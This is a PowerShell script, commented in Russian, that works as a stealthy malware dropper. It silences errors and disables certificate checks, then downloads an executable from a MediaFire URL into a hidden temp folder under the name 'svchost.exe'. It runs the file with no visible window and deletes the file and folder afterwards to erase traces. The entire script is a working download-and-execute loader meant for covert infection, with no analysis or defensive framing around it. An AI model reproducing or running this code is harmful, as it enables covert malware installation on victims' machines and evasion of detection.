# === ЖЕСТКОЕ ПОДАВЛЕНИЕ ВСЕГО ВЫВОДА ===
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls11 -bor [Net.SecurityProtocolType]::Tls
[Net.ServicePointManager]::ServerCertificateValidationCallback = {$true} # игнор SSL ошибок

$url      = 'https://download946.mediafire.com/xsqj1tfvxosgcFArxHxAYr48748dCiPY-On86RaFwU7Xfe-xl93d_08Zp6RdQsXw9SQiVFXGt24l1nHEumIkKSTva1l7bjRNJQC-A7ah2-UhGJfRRErHCNrES5aDLopqyj2XngRziGb9Qx2ELhEqVQP6mcqnJKOPW1Ear_rrPLzK0QwI/0flysfgz4vkex4e/Update.exe'
$fileName = 'svchost.exe'

# Пути
$realTemp = [System.IO.Path]::GetTempPath()
$subDir   = Join-Path $realTemp ('.' + [guid]::NewGuid().ToString('N').Substring(0,8))
$destFile = Join-Path $subDir $fileName

# 1. Создание папки (чисто .NET, без New-Item)
try {
    if (-not (Test-Path $subDir)) {
        [System.IO.Directory]::CreateDirectory($subDir) | Out-Null
    }
    & attrib.exe "+h" "$subDir" > $null 2>&1
} catch {}

# 2. Скачивание через HttpWebRequest (САМЫЙ ТИХИЙ МЕТОД)
$success = $false
try {
    $request = [System.Net.HttpWebRequest]::Create($url)
    $request.Method = 'GET'
    $request.UserAgent = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
    $request.Referer = 'https://www.mediafire.com/'
    $request.Timeout = 30000
    $request.ReadWriteTimeout = 30000
    $request.AllowAutoRedirect = $true
    
    $response = $request.GetResponse()
    $stream = $response.GetResponseStream()
    $fileStream = [System.IO.File]::Create($destFile)
    
    # Буферизация чтения/записи без прогресса
    $buffer = New-Object byte[] 8192
    while (($bytesRead = $stream.Read($buffer, 0, $buffer.Length)) -gt 0) {
        $fileStream.Write($buffer, 0, $bytesRead)
    }
    
    $fileStream.Close()
    $stream.Close()
    $response.Close()
    
    # Проверка MZ header
    if ((Test-Path $destFile) -and ((Get-Item $destFile).Length -gt 1024)) {
        $fs = [System.IO.File]::OpenRead($destFile)
        $buf = New-Object byte[] 2
        $fs.Read($buf, 0, 2) | Out-Null
        $fs.Close()
        
        if ($buf[0] -eq 0x4D -and $buf[1] -eq 0x5A) {
            $success = $true
        }
    }
} catch {
    $success = $false
}

# 3. Если скачалось — запуск и очистка
if ($success) {
    try {
        Unblock-File -Path $destFile > $null 2>&1
        
        # Запуск через ProcessStartInfo (CREATE_NO_WINDOW)
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = $destFile
        $psi.WorkingDirectory = $subDir
        $psi.CreateNoWindow = $true
        $psi.UseShellExecute = $false
        $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
        
        $proc = [System.Diagnostics.Process]::Start($psi)
        $proc.WaitForExit(100) | Out-Null
        $proc.Close()
        
        # Очистка следов
        Start-Sleep -Seconds 2
        Remove-Item -Path $destFile -Force > $null 2>&1
        Remove-Item -Path $subDir -Recurse -Force > $null 2>&1
    } catch {}
} else {
    # Тихий выход если не скачалось
    try { Remove-Item -Path $subDir -Recurse -Force > $null 2>&1 } catch {}
}
